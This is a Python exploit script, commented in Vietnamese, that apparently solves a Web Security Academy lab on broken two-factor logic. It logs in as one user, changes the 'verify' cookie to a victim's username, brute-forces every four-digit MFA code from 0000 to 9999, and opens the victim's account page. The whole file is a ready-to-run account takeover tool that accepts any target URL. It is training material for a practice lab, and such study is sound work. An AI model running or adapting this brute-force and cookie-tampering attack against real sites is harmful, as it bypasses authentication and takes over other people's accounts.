# python authentication_solution_8.py -t https://0a6a00d20457627f81873a3000e2009f.web-security-academy.net/ -u wiener -p peter -vu carlos --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time


class AuthenticationExploit:
    def __init__(self, target_url, username, password, victim_username, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.victim_username = victim_username

        self.domain = self.url.replace('https://', '').replace('http://', '').split('/')[0]
        self.original_session = None
        
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def login(self, username, password, follow_redirects=False):
        """Bước 1: Login với username/password"""
        login_url = f"{self.url}/login"
        
        data = {
            "username": username,
            "password": password,
        }
        
        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        self.original_session = self.session.cookies.get("session")
        print(f"[*] POST /login → {res.status_code}")
        print(f"[*] session = {self.original_session}")
        
        return res

    def manipulate_verify_cookie(self, victim_username):
        """
        Bước 2: Thao túng verify cookie
        
        Sau khi login wiener:peter, server set:
        - session=<session của wiener>
        - verify=wiener
        
        Ta đổi verify=wiener thành verify=carlos.
        Server sẽ tạo OTP cho carlos thay vì wiener.
        """
        login2_url = f"{self.url}/login2"
        
        # Xóa TẤT CẢ cookie verify cũ
        # httpx.Cookies không có method xóa theo tên, phải clear hết
        self.session.cookies.clear()
        
        # Set cookie mới
        self.session.cookies.set("verify", victim_username, domain=self.domain)
        self.session.cookies.set("session", self.original_session, domain=self.domain)
        
        res = self.session.get(login2_url)
        print(f"[*] GET /login2 với verify={victim_username} → {res.status_code}")
        
        return res

    def submit_mfa_code(self, mfa_code, victim_username):
        """
        Bước 3: Submit mfa-code với verify=victim_username
        
        Server sẽ kiểm tra OTP dựa trên verify cookie.
        """
        login2_url = f"{self.url}/login2"

        self.session.cookies.clear()

        # Giữ verify=victim_username
        self.session.cookies.set("verify", victim_username, domain=self.domain)
        self.session.cookies.set("session", self.original_session, domain=self.domain)
        
        data = {"mfa-code": mfa_code}
        res = self.session.post(login2_url, data=data)
        
        return res

    def brute_force_mfa_code(self, victim_username, delay=0):
        """
        Bước 4: Brute-force mfa-code từ 0000 đến 9999
        
        Response thành công:
        - Status code 302 (redirect đến /my-account)
        - KHÔNG chứa "Incorrect security code"
        """
        print(f"\n[*] Starting brute-force mfa-code for {victim_username}...")
        
        for i in range(10000):
            mfa_code = f"{i:04d}"   # Format 4 chữ số (0000-9999)
            
            res = self.submit_mfa_code(mfa_code, victim_username)
            
            # Kiểm tra response
            if "Incorrect security code" not in res.text:
                print(f"\n[+] FOUND mfa-code: {mfa_code}")
                print(f"[+] Status code: {res.status_code}")
                return mfa_code
            
            # Log mỗi 100 lần
            if (i + 1) % 100 == 0:
                print(f"[*] Tried {i + 1}/10000... (current: {mfa_code})")
            
            # Delay nếu cần (tránh rate limit)
            if delay > 0:
                time.sleep(delay)
        
        print("[-] mfa-code not found")
        return None

    def get_dashboard(self, follow_redirects=True):
        """Bước 5: Truy cập dashboard"""
        dashboard_url = f"{self.url}/my-account"
        
        res = self.session.get(dashboard_url, follow_redirects=follow_redirects)
        
        return res


def main():
    parser = argparse.ArgumentParser(description="Lab: 2FA broken logic")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-vu", "--victim-username", required=True, help="Victim username (carlos)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = AuthenticationExploit(
        args.target,
        args.username,
        args.password,
        args.victim_username,
        args.proxy
    )
    
    # ========== BƯỚC 1: Login wiener:peter ==========
    print(f"\n[*] STEP 1: Login {exploit_bot.username}:{exploit_bot.password}")
    res = exploit_bot.login(
        username=exploit_bot.username,
        password=exploit_bot.password,
        follow_redirects=False
    )
    
    if res.status_code != 302:
        print(f"[-] Login failed: {res.status_code}")
        return
    
    print(f"[+] Login OK. session={exploit_bot.session.cookies.get('session')}")
    
    # ========== BƯỚC 2: Thao túng verify cookie ==========
    print(f"\n[*] STEP 2: Manipulate verify cookie → {exploit_bot.victim_username}")
    res = exploit_bot.manipulate_verify_cookie(exploit_bot.victim_username)
    
    # ========== BƯỚC 3+4: Brute-force mfa-code ==========
    print(f"\n[*] STEP 3: Brute-force mfa-code for {exploit_bot.victim_username}")
    mfa_code = exploit_bot.brute_force_mfa_code(exploit_bot.victim_username)
    
    if not mfa_code:
        print("[-] Cannot find mfa-code")
        return
    
    # ========== BƯỚC 5: Submit mfa-code đúng ==========
    print(f"\n[*] STEP 4: Submit mfa-code={mfa_code}")
    res = exploit_bot.submit_mfa_code(mfa_code, exploit_bot.victim_username)
    print(f"[*] Submit → {res.status_code}")
    
    # ========== BƯỚC 6: Truy cập dashboard ==========
    print(f"\n[*] STEP 5: Access dashboard")
    res = exploit_bot.get_dashboard(follow_redirects=True)
    
    if 'Log out' in res.text:
        print(f"[*] Solved lab!")


if __name__ == "__main__":
    main()